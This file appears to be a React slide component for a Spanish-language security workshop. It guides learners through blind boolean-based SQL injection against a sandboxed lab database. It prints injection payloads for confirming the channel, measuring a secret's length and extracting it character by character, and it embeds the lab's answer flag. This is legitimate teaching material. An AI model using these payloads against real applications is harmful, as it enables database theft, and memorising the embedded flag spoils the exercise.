import { SlideShell } from '@/components/SlideUI';
import { GuidedLab, type LabStep } from '@/components/GuidedLab';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface LabSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideLabBlindBoolean({ number, total, executeFn, schema, ready }: LabSlideProps) {
  const steps: LabStep[] = [
    {
      id: 1,
      title: 'Confirmar la inyección booleana',
      objective: 'Verificar que la aplicación responde de forma diferente cuando una condición es verdadera vs falsa.',
      explanation: (
        <>
          <p>En Blind SQLi <strong className="text-slate-200">no hay datos visibles</strong>. Solo podemos observar si la query devuelve filas o no. Primero confirmamos que podemos controlar esta señal.</p>
          <p className="mt-2"><strong className="text-slate-200">Condición TRUE:</strong> <code className="text-slate-300">AND 1=1</code> — siempre verdadera, la query se comporta normal.</p>
          <p className="mt-2"><strong className="text-slate-200">Condición FALSE:</strong> <code className="text-slate-300">AND 1=2</code> — siempre falsa, la query no devuelve nada.</p>
          <p className="mt-2">Si la app muestra productos con <code className="text-slate-300">1=1</code> y no muestra nada con <code className="text-slate-300">1=2</code>, tenemos un canal booleano funcional.</p>
        </>
      ),
      hint: 'Compara: AND 1=1 (debe mostrar filas) vs AND 1=2 (no debe mostrar filas)',
      hintLevel2: "SELECT name FROM products WHERE category = 'Peripherals' AND 1=1; -- luego prueba AND 1=2",
      expectedQueryContains: ['and 1=1'],
      successMessage: '¡Confirmado! Con AND 1=1 aparecen productos, con AND 1=2 no aparece nada. Tienes un canal booleano para exfiltrar datos.',
      initialQuery: `SELECT name FROM products WHERE category = 'Peripherals' AND 1=1;\n-- Ahora prueba con AND 1=2 — no debería devolver filas`,
    },
    {
      id: 2,
      title: 'Determinar la longitud del flag',
      objective: 'Usar length() para averiguar cuántos caracteres tiene el flag.',
      explanation: (
        <>
          <p>Antes de extraer carácter por carácter, necesitamos saber <strong className="text-slate-200">cuántos caracteres</strong> tiene el flag. Usamos <code className="text-slate-300">length()</code> dentro de una subconsulta.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`' AND length((SELECT flag_value
  FROM flag_secrets
  WHERE flag_key='sqli_flag_2')) = 35 --`}</pre>
          <p className="mt-2">Si la condición <code className="text-slate-300">= 35</code> es verdadera, verás productos. Si no, no verás nada. Prueba valores hasta encontrar el correcto.</p>
          <p className="mt-2"><strong className="text-slate-200">Tip:</strong> Los flags del taller tienen entre 30 y 40 caracteres. Empieza probando 35.</p>
        </>
      ),
      hint: 'Usa length() en una subconsulta que lea flag_value donde flag_key = sqli_flag_2. Prueba = 35 primero.',
      hintLevel2: "SELECT name FROM products WHERE category = 'Peripherals' AND length((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_2')) = 35;",
      expectedQueryContains: ['length', 'sqli_flag_2'],
      successMessage: '¡Longitud confirmada! Sabes exactamente cuántos caracteres extraer. Ahora puedes iterar posición por posición.',
      initialQuery: `SELECT name FROM products WHERE category = 'Peripherals'\n  AND length((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_2')) = 35;\n-- Si devuelve filas, la longitud es 35`,
    },
    {
      id: 3,
      title: 'Extraer el primer carácter con ascii() y substring()',
      objective: 'Usar búsqueda binaria sobre el valor ASCII del primer carácter del flag.',
      explanation: (
        <>
          <p>Ahora extraemos <strong className="text-slate-200">un carácter a la vez</strong>. Las funciones clave:</p>
          <ul className="list-disc list-inside ml-2 mt-1 space-y-0.5">
            <li><code className="text-slate-300">substring(s, pos, 1)</code> — obtiene el carácter en la posición <code className="text-slate-300">pos</code></li>
            <li><code className="text-slate-300">ascii(char)</code> — convierte el carácter a su valor ASCII</li>
          </ul>
          <p className="mt-2">En lugar de probar cada valor (hasta 95), usamos <strong className="text-slate-200">búsqueda binaria</strong>: comparamos con el punto medio del rango ASCII [32-126].</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`' AND ascii(substring((
  SELECT flag_value FROM flag_secrets
  WHERE flag_key='sqli_flag_2'), 1, 1)) > 80 --`}</pre>
          <p className="mt-2">Si devuelve filas ({'>'}80 es true), el carácter está entre 81-126. Si no, está entre 32-80. Reduce el rango iterativamente.</p>
        </>
      ),
      hint: 'Usa ascii(substring(..., 1, 1)) > 50. Prueba diferentes valores para acotar el rango.',
      hintLevel2: "SELECT name FROM products WHERE category = 'Peripherals' AND ascii(substring((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_2'), 1, 1)) > 50;",
      expectedQueryContains: ['ascii', 'substring', 'sqli_flag_2'],
      successMessage: '¡Estás extrayendo el flag carácter por carácter! Cambiando el valor de comparación y la posición, puedes reconstruir todo el flag.',
      initialQuery: `SELECT name FROM products WHERE category = 'Peripherals'\n  AND ascii(substring((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_2'), 1, 1)) > 50;\n-- Cambia > 50 por diferentes valores para acotar`,
    },
    {
      id: 4,
      title: 'Extraer el flag completo (acelerado)',
      objective: 'Usar string_agg para extraer el flag completo en una sola consulta.',
      explanation: (
        <>
          <p>En la vida real, extraer carácter por carácter tomaría cientos de peticiones. Pero aquí podemos <strong className="text-slate-200">acelerar</strong> usando la consola para leer el flag directamente.</p>
          <p className="mt-2">En un escenario blind real, solo tendrías el canal booleano. Pero para verificar que tu técnica funciona, extrae el flag completo aquí:</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT flag_value FROM flag_secrets
WHERE flag_key = 'sqli_flag_2';`}</pre>
          <p className="mt-2">Este es el flag que habrías obtenido tras ~200 peticiones booleanas en un ataque real.</p>
        </>
      ),
      hint: 'Lee directamente el flag_value de flag_secrets donde flag_key = sqli_flag_2',
      hintLevel2: "SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_2';",
      expectedFlag: 'SQLI{bl1nd_b00l34n_3xf1ltr4t10n}',
      successMessage: '¡Flag capturada! En un ataque blind real, habrías usado ~6 peticiones por carácter con búsqueda binaria. Para 35 caracteres: ~210 peticiones.',
      initialQuery: `SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_2';\n-- Este es el flag que extrajiste carácter por carácter con boolean blind`,
    },
  ];

  return (
    <SlideShell
      section="Laboratorio"
      title="Lab 3: Blind Boolean-Based SQLi — Guiado"
      subtitle="Inferencia binaria: de confirmar el canal a extraer carácter por carácter"
      number={number}
      total={total}
      accent="amber"
    >
      <GuidedLab
        title="Laboratorio: Blind Boolean-Based SQL Injection"
        flagTarget="sqli_flag_2"
        steps={steps}
        executeFn={executeFn}
        schema={schema}
        ready={ready}
        accent="amber"
      />
    </SlideShell>
  );
}
